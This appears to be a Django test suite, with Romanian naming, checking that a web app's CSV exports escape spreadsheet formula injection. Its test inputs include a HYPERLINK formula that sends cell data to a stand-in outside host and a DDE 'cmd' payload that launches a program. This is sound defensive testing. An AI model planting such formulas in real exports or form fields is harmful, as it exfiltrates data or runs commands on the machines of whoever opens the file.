"""B64: exporturile CSV nu permit injecția de formule (=, +, -, @, tab, CR la începutul unei celule text)."""
import csv
import io
from decimal import Decimal

from django.test import TestCase, override_settings
from django.urls import reverse

from core.models import BudgetCategory, BudgetItem, MelodieSugerate, RaspunsSondaj, Sondaj
from core.services.csv_sigur import celula_sigura

from .helpers import creeaza_invitatie, creeaza_user

FORMULA = '=HYPERLINK("http://site-strain.ro/?d="&A1,"Click")'


def _randuri(raspuns):
    return list(csv.reader(io.StringIO(raspuns.content.decode("utf-8-sig"))))


class CelulaSiguraTest(TestCase):
    def test_prefix_doar_pentru_textul_periculos(self):
        for valoare in ("=1+1", "+40722", "-2", "@SUM(A1)", "\tx", "\rx"):
            with self.subTest(valoare=valoare):
                self.assertEqual(celula_sigura(valoare), "'" + valoare)
        self.assertEqual([celula_sigura(v) for v in ("Ion", "a=b", "", None)], ["Ion", "a=b", "", None])

    def test_numerele_raman_numere(self):
        self.assertEqual([celula_sigura(v) for v in (-5, Decimal("-12.50"), 1.5, True)],
                         [-5, Decimal("-12.50"), 1.5, True])


class ExporturiTest(TestCase):
    def setUp(self):
        self.owner = creeaza_user("ana")
        self.inv = creeaza_invitatie(self.owner, cu_poze=False)
        self.client.force_login(self.owner)

    def test_rsvp_trimis_public_cu_formula(self):
        """Fluxul real: un invitat trimite RSVP-ul cu o formulă în mesaj și în nume."""
        self.client.logout()
        self.client.post(reverse("inv_publica", kwargs={"slug_or_id": self.inv.link_personalizat}),
                         {"raspuns": "da", "prenume": "@Ion", "nume": "-Pop", "mesaj": FORMULA})
        self.client.force_login(self.owner)
        rand = _randuri(self.client.get(reverse("raspunsurile_mele"), {"export": "csv"}))[1]
        self.assertEqual((rand[0], rand[1], rand[7]), ("'-Pop", "'@Ion", "'" + FORMULA))
        self.assertEqual(rand[4], "1")  # numărul de persoane rămâne număr

    def test_buget_text_protejat_suma_negativa_numerica(self):
        categorie = BudgetCategory.objects.create(event=self.inv, name="=cmd|' /C calc'!A0")
        BudgetItem.objects.create(category=categorie, title="+Flori", vendor="@Florarie",
                                  estimated_amount=Decimal("100"), actual_amount=Decimal("150"))
        for url in (reverse("budget_export_summary") + f"?inv={self.inv.pk}",
                    reverse("budget_export_category", args=[categorie.pk])):
            with self.subTest(url=url):
                rand = _randuri(self.client.get(url))[1]
                self.assertEqual(rand[1:4], ["'=cmd|' /C calc'!A0", "'+Flori", "'@Florarie"])
                self.assertEqual(rand[6], "-50.00")  # număr, fără apostrof: se adună în Excel

    @override_settings(FEATURE_FLAGS={"playlist": True, "sondaje": True})
    def test_playlist_si_sondaje(self):
        MelodieSugerate.objects.create(invitation=self.inv, titlu="=1+1", artist="Artist", sugerat_de="+Ion",
                                       mesaj_dj="-dans")
        rand = _randuri(self.client.get(reverse("playlist_export_csv"), {"inv": self.inv.pk}))[1]
        self.assertEqual((rand[1], rand[3], rand[4]), ("'=1+1", "'+Ion", "'-dans"))

        sondaj = Sondaj.objects.create(invitation=self.inv, intrebare="Ce mâncăm?", tip="text")
        RaspunsSondaj.objects.create(sondaj=sondaj, raspuns_text=FORMULA, session_key="s")
        randuri = _randuri(self.client.get(reverse("sondaje_export_csv"), {"inv": self.inv.pk}))
        self.assertIn(["'" + FORMULA], randuri)
